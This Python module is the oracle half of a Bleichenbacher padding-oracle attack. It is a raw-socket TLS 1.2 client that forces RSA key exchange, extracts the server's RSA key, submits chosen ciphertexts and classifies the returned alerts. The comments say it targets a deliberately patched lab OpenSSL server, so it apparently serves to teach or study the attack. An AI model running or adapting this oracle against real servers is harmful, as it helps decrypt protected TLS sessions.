"""Minimal raw-socket TLS 1.2 client used by the Bleichenbacher oracle.

Only enough TLS is implemented to:

    1. Send a ClientHello advertising the single cipher suite
       TLS_RSA_WITH_AES_128_CBC_SHA (0x002F), forcing the server into the
       RSA key-exchange path that the attack targets.
    2. Read the server's flight of handshake messages (ServerHello,
       Certificate, ServerHelloDone) and surface the server's RSA public
       key from the certificate so the attacker can encrypt forged
       PreMasterSecrets.
    3. Send a chosen RSA ciphertext as the ClientKeyExchange.
    4. Send a junk ChangeCipherSpec + Finished pair so the server is
       forced to commit to either accepting the handshake (and then
       failing the Finished MAC check, yielding `bad_record_mac`) or
       rejecting the bad PKCS#1 padding outright (yielding
       `decrypt_error`, courtesy of the patched OpenSSL).
    5. Read the resulting fatal alert and classify it.

Nothing here aims to be a general-purpose TLS implementation — every
field that the lab server doesn't strictly need is fixed to a constant.
"""

from __future__ import annotations

import os
import socket
import struct
from dataclasses import dataclass

# TLS constants ---------------------------------------------------------------

TLS_1_2 = b"\x03\x03"

# Cipher suite TLS_RSA_WITH_AES_128_CBC_SHA (RFC 5246 A.5).
CIPHER_SUITE_RSA_AES128_SHA = b"\x00\x2f"

# Record types (RFC 5246 §6.2.1).
RT_CHANGE_CIPHER_SPEC = 20
RT_ALERT = 21
RT_HANDSHAKE = 22
RT_APPLICATION_DATA = 23

# Handshake types (RFC 5246 §7.4).
HT_CLIENT_HELLO = 1
HT_SERVER_HELLO = 2
HT_CERTIFICATE = 11
HT_SERVER_HELLO_DONE = 14
HT_CLIENT_KEY_EXCHANGE = 16
HT_FINISHED = 20

# Alert descriptions we care about (RFC 5246 §7.2.2).
ALERT_BAD_RECORD_MAC = 20
ALERT_DECRYPT_ERROR = 51
ALERT_HANDSHAKE_FAILURE = 40


# ----------------------------------------------------------------------------


@dataclass
class HandshakeFlight:
    """The server's first flight of handshake messages we care about."""

    server_random: bytes
    certificate_der: bytes  # raw DER of the leaf cert (first in the chain)


@dataclass
class OracleResponse:
    """Result of one oracle query."""

    alert_level: int | None
    alert_desc: int | None
    closed_without_alert: bool

    @property
    def padding_was_valid(self) -> bool:
        """Map the server's response to a PKCS#1 v1.5 padding-validity bit.

        With our patched OpenSSL, the rule is:
          - bad padding   → fatal `decrypt_error` (51), sent immediately
                            after CKE without waiting for our junk Finished
          - good padding  → fatal `bad_record_mac` (20), sent after the
                            server has tried (and failed) to verify our
                            junk Finished record under the keys it derived
                            from the genuine PreMasterSecret
        """
        return self.alert_desc == ALERT_BAD_RECORD_MAC


# Record/handshake helpers ----------------------------------------------------


def _u24(n: int) -> bytes:
    return struct.pack(">I", n)[1:]


def _build_record(rtype: int, payload: bytes) -> bytes:
    return bytes([rtype]) + TLS_1_2 + struct.pack(">H", len(payload)) + payload


def _build_handshake(htype: int, body: bytes) -> bytes:
    return bytes([htype]) + _u24(len(body)) + body


def _build_client_hello() -> bytes:
    random = os.urandom(32)
    session_id = b""
    cipher_suites = CIPHER_SUITE_RSA_AES128_SHA
    compression_methods = b"\x00"  # null only

    body = (
        TLS_1_2
        + random
        + bytes([len(session_id)])
        + session_id
        + struct.pack(">H", len(cipher_suites))
        + cipher_suites
        + bytes([len(compression_methods)])
        + compression_methods
        # No extensions — TLS 1.2 servers must accept ClientHellos without them.
    )
    return _build_record(RT_HANDSHAKE, _build_handshake(HT_CLIENT_HELLO, body))


def _recv_exact(sock: socket.socket, n: int) -> bytes:
    buf = b""
    while len(buf) < n:
        chunk = sock.recv(n - len(buf))
        if not chunk:
            return buf
        buf += chunk
    return buf


def _read_record(sock: socket.socket) -> tuple[int, bytes] | None:
    """Read one TLS record. Returns (content_type, payload) or None on close."""
    header = _recv_exact(sock, 5)
    if len(header) < 5:
        return None
    rtype = header[0]
    length = struct.unpack(">H", header[3:5])[0]
    payload = _recv_exact(sock, length)
    if len(payload) < length:
        return None
    return rtype, payload


# Server flight parsing -------------------------------------------------------


def _parse_handshake_messages(buf: bytes) -> list[tuple[int, bytes]]:
    """Split a concatenated handshake-record payload into individual messages."""
    messages = []
    i = 0
    while i + 4 <= len(buf):
        htype = buf[i]
        length = int.from_bytes(buf[i + 1 : i + 4], "big")
        body = buf[i + 4 : i + 4 + length]
        if len(body) < length:
            break
        messages.append((htype, body))
        i += 4 + length
    return messages


def _read_server_flight(sock: socket.socket) -> HandshakeFlight:
    """Read records until we've seen ServerHelloDone."""
    handshake_buf = b""
    server_random: bytes | None = None
    certificate_der: bytes | None = None
    saw_done = False

    while not saw_done:
        rec = _read_record(sock)
        if rec is None:
            raise ConnectionError("server closed connection during handshake")
        rtype, payload = rec
        if rtype == RT_ALERT:
            level, desc = payload[0], payload[1]
            raise ConnectionError(f"server sent alert during handshake: level={level} desc={desc}")
        if rtype != RT_HANDSHAKE:
            raise ConnectionError(f"unexpected record type {rtype} during handshake")
        handshake_buf += payload

        for htype, body in _parse_handshake_messages(handshake_buf):
            if htype == HT_SERVER_HELLO:
                # ServerHello body: version(2) || random(32) || session_id_len(1) || ...
                server_random = body[2:34]
            elif htype == HT_CERTIFICATE:
                # Body: cert_list_len(3) || (cert_len(3) || cert_DER)+
                # We only care about the first (leaf) certificate.
                cert_len = int.from_bytes(body[3:6], "big")
                certificate_der = body[6 : 6 + cert_len]
            elif htype == HT_SERVER_HELLO_DONE:
                saw_done = True
                break

        # Trim the buffer to drop fully-parsed messages so the next read
        # only re-parses anything that's still partial.
        consumed = 0
        for htype, body in _parse_handshake_messages(handshake_buf):
            consumed += 4 + len(body)
        handshake_buf = handshake_buf[consumed:]

    if server_random is None or certificate_der is None:
        raise ConnectionError("server flight missing ServerHello or Certificate")
    return HandshakeFlight(server_random=server_random, certificate_der=certificate_der)


# Oracle entry point ----------------------------------------------------------


def query_oracle(host: str, port: int, ciphertext: bytes, timeout: float = 5.0) -> OracleResponse:
    """Send `ciphertext` as the ClientKeyExchange and observe the server's reaction."""
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.settimeout(timeout)
    try:
        sock.connect((host, port))
        sock.sendall(_build_client_hello())
        _read_server_flight(sock)

        # ClientKeyExchange: 2-byte length prefix, then the RSA ciphertext.
        cke_body = struct.pack(">H", len(ciphertext)) + ciphertext
        sock.sendall(_build_record(RT_HANDSHAKE, _build_handshake(HT_CLIENT_KEY_EXCHANGE, cke_body)))

        # ChangeCipherSpec — required by the protocol; payload is a single 0x01 byte.
        sock.sendall(_build_record(RT_CHANGE_CIPHER_SPEC, b"\x01"))

        # Junk Finished. The server expects an encrypted handshake record here;
        # we send 64 zero bytes. With good PKCS#1 padding the server has real
        # keys and will fail the MAC check; with bad padding our patched
        # OpenSSL will already have aborted before reading this.
        sock.sendall(_build_record(RT_HANDSHAKE, b"\x00" * 64))

        rec = _read_record(sock)
        if rec is None:
            return OracleResponse(alert_level=None, alert_desc=None, closed_without_alert=True)
        rtype, payload = rec
        if rtype == RT_ALERT and len(payload) >= 2:
            return OracleResponse(
                alert_level=payload[0], alert_desc=payload[1], closed_without_alert=False
            )
        # Unexpected — treat as inconclusive.
        return OracleResponse(alert_level=None, alert_desc=None, closed_without_alert=False)
    except socket.timeout:
        return OracleResponse(alert_level=None, alert_desc=None, closed_without_alert=True)
    finally:
        try:
            sock.close()
        except OSError:
            pass


def fetch_server_public_key(host: str, port: int, timeout: float = 5.0) -> tuple[int, int]:
    """Open one handshake and return the server certificate's RSA (n, e)."""
    from cryptography.hazmat.primitives.serialization import load_der_public_key
    from cryptography.x509 import load_der_x509_certificate

    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.settimeout(timeout)
    try:
        sock.connect((host, port))
        sock.sendall(_build_client_hello())
        flight = _read_server_flight(sock)
    finally:
        try:
            sock.close()
        except OSError:
            pass

    cert = load_der_x509_certificate(flight.certificate_der)
    pubkey = cert.public_key()
    numbers = pubkey.public_numbers()
    return numbers.n, numbers.e
